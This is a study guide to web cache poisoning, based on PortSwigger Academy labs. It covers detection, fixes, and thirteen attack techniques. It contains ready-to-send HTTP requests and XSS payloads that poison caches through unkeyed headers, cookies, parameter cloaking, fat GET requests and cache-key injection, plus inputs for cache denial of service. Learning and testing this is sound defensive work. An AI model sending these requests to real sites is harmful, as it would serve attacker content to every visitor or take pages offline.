# Web cache poisoning

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Web cache poisoning*

Placeholders: `TARGET` is the vulnerable site and `EXPLOIT-SERVER` is a server you control.

## Description

A cache stores responses and gives them to other users. To know whether two requests are "the same", it compares only some parts: the **cache key** (normally path, query string and `Host`). Everything else is **unkeyed**.

If an unkeyed input changes the response in a dangerous way, the attacker sends it once, the response is stored, and everybody who asks for that page receives it.

| Family | What fails |
| --- | --- |
| Design flaws | A header or cookie changes the response but is not in the key |
| Implementation flaws | The key is built from a transformed version of the request: without port, without query string, decoded... |

Do not confuse it with **web cache deception**: there, the attacker makes the cache store the victim's private data. Here, the victim receives the attacker's content.

The impact depends on what is stored and on how many people visit the page.

## How to detect it

1. **Find a cache oracle:** a cacheable page that shows whether the response comes from the cache.

| Signal | Meaning |
| --- | --- |
| `X-Cache: hit` / `miss` | From the cache / from the server |
| `Age: 174` | Seconds in the cache |
| `Cache-Control: public, max-age=1800` | How long it lasts |
| `Vary: User-Agent` | That header should also be part of the key. Some CDNs ignore it |
| Different response time | Useful when there are no headers |

2. **Always add a cache buster** (`?cb=1234`), so that real users do not receive your tests.
3. **Look for unkeyed inputs.** With Param Miner: right-click > "Guess headers" and "Guess GET parameters".
4. **Check the key.** Send a request with the change and then a normal one. If the second returns the change with `hit`, that part is unkeyed.
5. **Look for the gadget:** reflection, script URL, redirect, JSONP, JSON data.
6. Get it stored, and check it from a clean browser.

Some servers show the key if you ask for it:

```text
Pragma: x-get-cache-key
Pragma: akamai-x-get-cache-key
```

**Other cache busters**, if the query string is not in the key: `Origin: https://cb1.TARGET`, `Accept: */*, text/cb1`, `Accept-Encoding: gzip, cb1`, `Cookie: cb=1`. Or equivalent paths: `//` (Apache), `/%2F` (Nginx), `/index.php/xyz` (PHP), `/(A(xyz))/` (.NET).

## How to fix or prevent it

1. Cache only really static responses, or disable the cache if it is not needed.
2. Disable headers that the site does not need, such as `X-Forwarded-Host` or `X-Original-URL`. Check the defaults of the CDN and the framework.
3. If you want to exclude something from the key, **rewrite the request** so that the application does not see it either.
4. Do not accept `GET` with a body.
5. Fix client-side vulnerabilities even if they seem impossible to exploit: the cache can make them exploitable.

Vulnerable:

```html
<script src="https://<?= $_SERVER['HTTP_X_FORWARDED_HOST'] ?>/assets/js/app.js"></script>
```

Fixed:

```html
<script src="/assets/js/app.js"></script>
```

In Nginx, removing the header before it reaches the application (not from the Academy):

```nginx
proxy_set_header X-Forwarded-Host "";
```

## Techniques and payloads

### 1. Unkeyed header

**When:** the page builds absolute URLs from a header.

**Identify:** the domain you send appears in the HTML, and still appears when you repeat the request without the header.

```http
GET /?cb=1234 HTTP/1.1
Host: TARGET
X-Forwarded-Host: EXPLOIT-SERVER
```

If it is used to load a script, host your own file at the same path. If it is only reflected, try to close the attribute:

```text
X-Forwarded-Host: a."><script>alert(1)</script>
```

Lab: Web cache poisoning with an unkeyed header (Practitioner)

### 2. Unkeyed cookie

**When:** a cookie value (language, server, version) appears in the page.

```text
Cookie: fehost=x"-alert(1)-"x
```

Lab: Web cache poisoning with an unkeyed cookie (Practitioner)

### 3. Several headers together

**When:** one header alone does nothing.

**Identify:** `X-Forwarded-Scheme` with a value other than `https` causes a redirect. Adding `X-Forwarded-Host` changes its destination.

```http
GET /assets/js/app.js?cb=1234 HTTP/1.1
Host: TARGET
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: EXPLOIT-SERVER
```

Poisoning the redirect of a **script** means every page that imports it loads yours.

Lab: Web cache poisoning with multiple headers (Practitioner)

### 4. Unknown header and selected victims

**When:** Param Miner finds a rare header (`X-Host`), and the response has `Vary: User-Agent`.

Only users with the same `User-Agent` receive the poisoned response, so you need to know the victim's. If the site allows images in comments, an image from your server gives it to you:

```html
<img src="https://EXPLOIT-SERVER/foo">
```

Lab: Targeted web cache poisoning using an unknown header (Practitioner)

### 5. Poison data to reach a DOM XSS

**When:** the header does not control a script, but the address of a JSON file that the page inserts without cleaning.

On your server, at the same path as the original file, with the same structure:

```http
HTTP/1.1 200 OK
Content-Type: application/json
Access-Control-Allow-Origin: *

{"country":"<img src=1 onerror=alert(1)>"}
```

Without the CORS header, the browser does not let the page read it.

**If it is not stored:** check whether the response has `Set-Cookie`. Many caches do not store those. Repeat the request with a session cookie already set.

Lab: Web cache poisoning to exploit a DOM vulnerability via a cache with strict cacheability criteria (Expert)

### 6. Chain two poisoned pages

**When:** the vulnerable page is not the one the victim visits.

**Idea:** poison page B with the payload, and page A with a redirect to B.

`X-Original-URL` can change the path the application processes, while the key keeps the original one:

```http
GET / HTTP/1.1
Host: TARGET
X-Original-URL: /setlang\es
```

What is new is the backslash: `/setlang/es` returns `Set-Cookie` and is not cached, but `/setlang\es` gives a previous redirect that normalizes it, and that one is.

Lab: Combining web cache poisoning vulnerabilities (Expert)

### 7. Unkeyed query string or parameter

**When:** you change the parameters and still get `hit`.

**Identify:** use `Origin` as the cache buster. When there is a `miss`, look for your parameters in the response.

```text
GET /?x='/><script>alert(1)</script>
```

If only some are excluded, they are usually analytics parameters (`utm_content`, `utm_source`):

```text
GET /?utm_content='/><script>alert(1)</script>
```

A reflected XSS becomes stored for anybody visiting the normal URL.

Labs:

- Web cache poisoning via an unkeyed query string (Practitioner)
- Web cache poisoning via an unkeyed query parameter (Practitioner)

### 8. Parameter cloaking

**When:** the excluded parameter has no useful effect, but the one that has it is in the key.

**Identify:** cache and server separate parameters differently. Ruby on Rails with Rack 2 also accepts `;`, and keeps the last repeated value.

```text
GET /js/region.js?callback=loadRegion&utm_content=x;callback=alert(1)
```

| Who | What it sees |
| --- | --- |
| Cache | `callback=loadRegion`, and `utm_content`, which it ignores |
| Server | `callback=alert(1)` |

Variant if the cache treats every `?` as a separator: `/?example=123?utm_content=PAYLOAD`.

Lab: Parameter cloaking (Practitioner)

### 9. GET with a body ("fat GET")

**When:** the server reads parameters from the body of a `GET`, and the cache does not look at it.

```http
GET /js/region.js?callback=loadRegion HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Content-Length: 17

callback=alert(1)
```

If it does not work, try adding `X-HTTP-Method-Override: POST`.

Lab: Web cache poisoning via a fat GET request (Practitioner)

### 10. URL normalization

**When:** there is a reflected XSS that works in Repeater but not in the browser, because the browser encodes the characters.

**Identify:** the cache decodes before building the key, so both versions share one.

```text
GET /random</p><script>alert(1)</script><p>x
```

Send it from Repeater, and then open the same URL in the browser before it expires. This one does need the victim to open the link.

Lab: URL normalization (Practitioner)

### 11. Cache key injection

**When:** a header in the key is vulnerable, but the victim's browser would never send it.

**Identify:** with `Pragma: x-get-cache-key`, see how the parts are joined. If the separator (`__`, `$$`) is not escaped, two different requests can give the same key:

```http
GET /path?param=123 HTTP/1.1
Origin: '-alert(1)-'__
```

```http
GET /path?param=123__Origin='-alert(1)-'__ HTTP/1.1
```

The first poisons. The second is a normal URL that a victim can open. In practice, it is usually combined with another flaw, such as parameter pollution or header injection.

Lab: Cache key injection (Expert)

### 12. Internal cache by fragments

**When:** the application stores pieces of the page separately.

**Identify:** send `X-Forwarded-Host` several times with a cache buster. One of the URLs takes longer to change than the others, and keeps your value after you remove the header.

```http
GET /?cb=1234 HTTP/1.1
Host: TARGET
X-Forwarded-Host: EXPLOIT-SERVER
```

**Careful:** the cache buster does not protect here. The fragment may be shown on every page and to every user. Use only a domain you control.

Lab: Internal cache poisoning (Expert)

### 13. Unkeyed port

In the theory, without a dedicated lab. If the redirect uses `Host` with the port, but the key omits it:

```text
Host: TARGET:1337
```

All visitors are sent to a port that does not respond. If the port accepts text, it may allow XSS.

## Beyond the Academy

Additions that do not come from the Academy.

### Denial of service by cache (CPDoS)

If an error response is stored, the page stops working for everybody. Common causes:

| Request | Error stored |
| --- | --- |
| Very large header | `400` |
| Header with a control character | `400` |
| `X-HTTP-Method-Override: DELETE` | `404` or `405` |

Test it only with a cache buster.

### More headers to try

```text
X-Forwarded-Prefix   X-Forwarded-Port   X-Forwarded-Proto   X-Rewrite-URL
X-Original-Host      Forwarded          True-Client-IP      Accept-Language
```

In Next.js, also check `x-middleware-prefetch`, `Rsc` and `x-invoke-status`: there have been public cache poisoning cases related to internal headers.

### Loop to check whether it is still stored

```bash
for i in $(seq 1 10); do
  curl -s -D - -o /dev/null "https://TARGET/?cb=1234" | grep -iE '^(x-cache|age|cf-cache-status)'
  sleep 3
done
```

### Headers by provider

| Provider | Signal |
| --- | --- |
| Cloudflare | `CF-Cache-Status: HIT` |
| CloudFront | `X-Cache: Hit from cloudfront` |
| Fastly / Varnish | `X-Served-By`, `X-Varnish` with two numbers |
| Akamai | `X-Cache: TCP_HIT` |

CDNs have one cache per region: your test may not appear in another country.

### Safe testing

- Never remove the cache buster on a real site without permission.
- For the proof, two clean sessions (or two IPs) with the same cache buster are enough.
- Note the duration of the cache, and check that your test has expired.

### Avoiding false positives

- An unkeyed header that is reflected is not a vulnerability if the response is **not stored**.
- Check that the second request, **without** the header, receives the content.
- If your browser already had the page, the result may come from its local cache.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why can a cache make an "unexploitable" XSS exploitable?</summary>

An XSS in a request header needs the victim's browser to send that header, which an attacker normally cannot force. If the header is not in the cache key, the attacker sends it once and the stored response reaches everyone who requests the normal URL.

</details>

<details>
<summary>What is the common cause of parameter cloaking and "fat GET" requests?</summary>

The cache and the application read the same request differently. In cloaking, they split the parameters at different characters. In a fat GET, the application reads a body that the cache ignores. In both, the key describes a harmless request and the response belongs to another one.

</details>

<details>
<summary>Why is it risky to exclude a parameter from the cache key?</summary>

If the application still reads it, the parameter becomes an unkeyed input. The safe way is to remove it from the request before it reaches the application, so that the key and the response depend on the same data.

</details>

<details>
<summary>Why does a cache buster not make every test safe?</summary>

It only separates entries in a cache that uses it in the key. An application with an internal cache of page fragments may store the poisoned part and show it on every page. Tests should use only a domain controlled by the tester, never one that others could register.

</details>

## References

- [Practical Web Cache Poisoning](https://portswigger.net/research/practical-web-cache-poisoning)
- [Web Cache Entanglement: Novel Pathways to Poisoning](https://portswigger.net/research/web-cache-entanglement)
